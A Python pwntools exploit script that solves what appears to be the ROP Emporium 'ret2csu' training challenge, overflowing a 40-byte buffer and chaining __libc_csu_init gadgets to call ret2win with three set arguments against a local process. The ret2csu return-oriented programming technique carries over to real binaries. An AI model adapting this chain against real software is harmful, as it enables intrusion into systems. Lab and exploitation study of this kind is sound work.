from pwn import *

binary = './ret2csu'
elf= context.binary = ELF(binary)
context.log_level= "debug"


GAD1 = 0x400680 

"""
400680:	4c 89 fa             	mov    rdx,r15
400683:	4c 89 f6             	mov    rsi,r14
400686:	44 89 ef             	mov    edi,r13d
400689:	41 ff 14 dc          	call   QWORD PTR [r12+rbx*8]
40068d:       48 83 c3 01             add    rbx,0x1
400691:       48 39 dd                cmp    rbp,rbx
400694:       75 ea                   jne    400680 <__libc_csu_init+0x40>
400696:       48 83 c4 08             add    rsp,0x8
40069a:       5b                      pop    rbx
40069b:       5d                      pop    rbp
40069c:       41 5c                   pop    r12
40069e:       41 5d                   pop    r13
4006a0:       41 5e                   pop    r14
4006a2:       41 5f                   pop    r15
4006a4:       c3                      ret
"""


GAD2 = 0x40069a
 
"""
40069a:	5b                   	pop    rbx
40069b:	5d                   	pop    rbp
40069c:	41 5c                	pop    r12
40069e:	41 5d                	pop    r13
4006a0:	41 5e                	pop    r14
4006a2:	41 5f                	pop    r15
4006a4:	c3                   	ret
"""


ret2win_plt = elf.plt['ret2win']
ret2win_got =elf.got['ret2win']
OFFSET = 40
POP_RDI = 0x00000000004006a3
RET = 0x00000000004004e6
arg1=0xDEADBEEFDEADBEEF
arg2=0xCAFEBABECAFEBABE
arg3=0xD00DF00DD00DF00D
func_without_parameter_that_return = elf.get_section_by_name('.fini_array').header.sh_addr

print(hex(func_without_parameter_that_return))
payload = flat(
    b"A"*OFFSET,
    GAD2 ,
    0,
    1,
    func_without_parameter_that_return,
    0,
    arg2,
    arg3,
    
    GAD1,
   
    0, 0, 0, 0, 0, 0, 0, # clean after GAD1
    
    POP_RDI,
    arg1,
    RET,
    elf.plt['ret2win']
)

p = process()


p.recvuntil(b'> ')
p.sendline(payload)
p.interactive()